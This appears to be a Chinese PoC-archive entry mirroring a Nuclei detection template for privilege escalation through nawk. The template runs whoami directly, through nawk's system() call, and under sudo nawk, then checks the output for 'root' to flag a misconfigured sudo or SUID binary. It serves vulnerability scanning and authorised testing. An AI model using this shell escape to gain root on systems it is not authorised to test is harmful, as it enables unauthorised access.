---
title: 'privesc-nawk: nawk - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nawk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-nawk.yaml
biupoc_url: https://poc.biu.life/ti/oL_upOutdrTc-D6wneGsl6KfWPITtjUNgzV6QRADTD9os5OIAaB6Z1I1Ikj7XFm-pz8mBH4Tp2AqY3XAuQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-nawk.yaml
- https://mygit.osfipin.com/release/139076779
- https://kalilinuxtutorials.com/v9-7-5-local-privilege-escalation/
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-nawk: nawk - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oL_upOutdrTc-D6wneGsl6KfWPITtjUNgzV6QRADTD9os5OIAaB6Z1I1Ikj7XFm-pz8mBH4Tp2AqY3XAuQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nawk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

nawk is an implementation of the AWK programming language. It is a text-processing language that is commonly used for pattern scanning and processing of text files. nawk provides powerful features for data extraction, reporting, and manipulation, making it a valuable tool for text processing tasks in shell scripts and command-line environments.

## PoC

```yaml
id: privesc-nawk

info:
  name: nawk - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    nawk is an implementation of the AWK programming language. It is a text-processing language that is commonly used for pattern scanning and processing of text files. nawk provides powerful features for data extraction, reporting, and manipulation, making it a valuable tool for text processing tasks in shell scripts and command-line environments.
  reference:
    - https://gtfobins.github.io/gtfobins/nawk/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,nawk,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      nawk 'BEGIN {system("whoami")}'

  - engine:
      - sh
      - bash
    source: |
      sudo nawk 'BEGIN {system("whoami")}'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100afce61790c5027e0b4a81e0506e18ad07ac5e8c2c8218f625514bb20d62be2d3022100f2f585eaa88f7f5ae2eb2cd635445b7f5c59889f47a6107636cf1a0b60c3d149:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-nawk-nawk-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-nawk-nawk-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-nawk.yaml
- https://mygit.osfipin.com/release/139076779
- https://kalilinuxtutorials.com/v9-7-5-local-privilege-escalation/
- https://www.piwheels.org/logs/0000/1146/3624.txt
